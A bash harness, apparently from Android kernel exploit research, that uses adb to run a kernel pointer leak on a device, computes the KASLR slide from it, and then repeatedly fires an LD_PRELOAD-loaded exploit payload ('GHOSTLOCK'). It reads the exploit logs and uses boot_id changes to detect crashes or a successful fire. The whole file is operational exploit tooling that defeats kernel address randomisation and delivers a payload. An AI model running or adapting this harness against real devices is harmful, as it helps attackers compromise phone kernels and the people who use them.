#!/bin/bash
# Run on the lab host (android-lab). Fires the payload on each fresh boot,
# re-deriving the slide from perf id=21, until boot_id changes or the boot dies.
S="${S:?serial required}"
TRIES_PER_BOOT=${TRIES_PER_BOOT:-6}
ROUNDS=${ROUNDS:-6}

wait_dev() {
  for _ in $(seq 1 45); do
    adb -s "$S" shell true >/dev/null 2>&1 && return 0
    sleep 4
  done
  return 1
}

boot_id() { adb -s "$S" shell "cat /proc/sys/kernel/random/boot_id" 2>/dev/null | tr -d '\r'; }

slide() {
  local ip
  ip=$(adb -s "$S" shell "/data/local/tmp/perf_leak 200" 2>/dev/null |
       grep -E '^IP id=21' | head -1 | sed -E 's/.*ip=//' | tr -d '\r')
  [ -n "$ip" ] || return 1
  python3 -c "print('%x' % (0x$ip - 0xffffff800808c148))"
}

for round in $(seq 1 "$ROUNDS"); do
  wait_dev || { echo "round $round: no device"; exit 1; }
  sleep 4
  B0=$(boot_id)
  SL=$(slide) || { echo "round $round: no slide"; continue; }
  echo "round $round boot=$B0 slide=$SL"
  for t in $(seq 1 "$TRIES_PER_BOOT"); do
    adb -s "$S" shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$SL GHOSTLOCK_PAYLOAD=1 \
        LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 20 id </dev/null >/dev/null 2>&1" >/tmp/fire_${round}_${t}.out 2>&1
    sleep 0.3
    L=$(adb -s "$S" shell "ls -t /data/local/tmp/log_*.txt 2>/dev/null | head -1" 2>/dev/null | tr -d '\r')
    if [ -n "$L" ]; then adb -s "$S" shell "cat $L" >> /tmp/fire_${round}_${t}.out 2>/dev/null; fi
    B1=$(boot_id)
    if [ -z "$B1" ]; then
      echo "  try $t: device gone (crash) -> reboot"; break
    fi
    if [ "$B1" != "$B0" ]; then
      echo "  try $t: BOOT_ID CHANGED $B0 -> $B1"
      grep -E 'CONFIRMED|post-fire|ret=' /tmp/fire_${round}_${t}.out | tail -3
      exit 0
    fi
    echo "  try $t: no change (ret=$(grep -oE 'ret=-?[0-9]+' /tmp/fire_${round}_${t}.out | tail -1))"
  done
done
echo "no fire landed"
exit 2
